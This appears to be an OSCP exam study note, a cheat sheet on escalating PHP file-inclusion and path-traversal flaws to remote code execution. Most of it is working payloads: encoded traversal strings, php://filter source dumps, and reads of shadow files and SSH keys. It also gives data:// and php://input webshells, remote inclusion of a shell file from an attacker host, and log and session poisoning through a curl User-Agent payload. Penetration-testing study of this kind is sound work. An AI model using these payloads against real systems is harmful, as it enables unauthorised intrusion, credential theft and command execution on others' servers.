---
title: LFI and RFI to RCE
description: Turn a file-inclusion or path-traversal primitive into source disclosure
  and code execution
tags:
  - oscp
  - techniques
  - web
  - lfi
  - rfi
  - rce
  - initial-access
---

# LFI and RFI to RCE

## When to use it

A parameter names a file, page, template, language, or path: `?page=`, `?file=`, `?lang=`, `?include=`, `?template=`, `?view=`, download/export links. Suspect inclusion whenever changing the value changes which content renders, or an error leaks a filesystem path.

## Method

1. Confirm traversal: read a known file and compare the response to a random path.
2. Decide the primitive: file **read** only, or inclusion that **executes** PHP.
3. Read source with `php://filter` to understand validation and find secrets/paths.
4. Escalate read to execution via a wrapper, log/session poisoning, or RFI.
5. Trigger, confirm the identity, then convert to a stable shell.
6. Preserve the exact traversal string and the sink that executed.

## Confirm the read primitive

```bash
# Classic traversal (Linux / Windows)
?file=../../../../../../../../etc/passwd
?file=..\..\..\..\..\..\Windows\win.ini
?file=/etc/passwd%00                 # PHP < 5.3 null-byte truncation
# Encoded traversal if ../ is filtered
%2e%2e%2f   %252e%252e%252f   ..%c0%af   ....//
```

Read PHP source instead of executing it (reveals creds, paths, filters):

```bash
?page=php://filter/convert.base64-encode/resource=index
?page=php://filter/convert.base64-encode/resource=config.php
# then: base64 -d to recover plaintext
```

High-value files: `/etc/passwd`, `/etc/shadow`, `~/.ssh/id_rsa`, `/var/www/html/config.php`, `/proc/self/environ`, `/proc/self/cmdline`, and the web app's own config. Full lists in the [[OSCP/Reference/Web#Local File Inclusion (LFI)|web reference LFI section]].

## Read to execution

```bash
# 1. data:// wrapper (allow_url_include=On)
?page=data://text/plain;base64,<base64 of <?php system($_GET['c']);?>>&c=id

# 2. php://input (POST the PHP body; allow_url_include=On)
?page=php://input    (POST body: <?php system('id'); ?>)

# 3. php://filter chain RCE (no url_include needed) — generate the chain
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'

# 4. RFI — include remote code (allow_url_include=On)
?page=http://<LHOST>/shell.txt   (host a .txt holding <?php system($_GET['c']);?>)
```

### Log poisoning (read-to-RCE when wrappers are off)

Inject PHP into a log the app will include, then include that log.

```bash
# 1. poison the User-Agent (lands in the access log)
curl -A "<?php system(\$_GET['c']); ?>" http://<RHOST>/
# 2. include the poisoned log and run commands
?file=/var/log/apache2/access.log&c=id
# Other sinks: /var/log/auth.log (poison via SSH username), /proc/self/environ,
# the mail spool (/var/mail/www-data), or a session file (see below).
```

### PHP session poisoning

Write PHP into your own session file, then include it.

```bash
# 1. get a value you control into the session, then include it:
?file=/var/lib/php/sessions/sess_<YOUR_PHPSESSID>&c=id
```

## Signals

| Signal                                                   | Path to execution                                        |
|----------------------------------------------------------|----------------------------------------------------------|
| `/etc/passwd` returns                                    | Traversal confirmed — try `php://filter` for source next |
| PHP source comes back rendered (blank/HTML), not as text | Inclusion **executes** — go straight for a wrapper/RFI   |
| `allow_url_include=On` (seen in phpinfo/source)          | `data://`, `php://input`, or RFI all viable              |
| Wrappers disabled, but a log/session is readable         | Log or session poisoning                                 |
| Only file read, no execution                             | Dump creds/keys and pivot to SSH or another service      |

## HTB examples

- [[Writeups/HTB-Machines/Chemistry|Chemistry]]: post-foothold LFI on a Werkzeug/Flask app exposed internal files that advanced the chain.
- [[Writeups/HTB-Machines/UnderPass|UnderPass]]: a versioned web app with documented file-inclusion behavior guided the entry point.

## Stop conditions

Do not jump to a shell before you know whether the primitive **reads** or **executes**. State the parameter, the exact traversal string, the file proven readable, and (if executing) the wrapper or poisoned sink. Read any public exploit's source before running it ([[OSCP/03-Initial-Access/Service-Exploitation|service exploitation]]).

Next: catch the shell with the [[OSCP/Reference/Shells|shells reference]]; dumped keys/creds feed [[OSCP/03-Initial-Access/Credential-Attacks|credential attacks]].
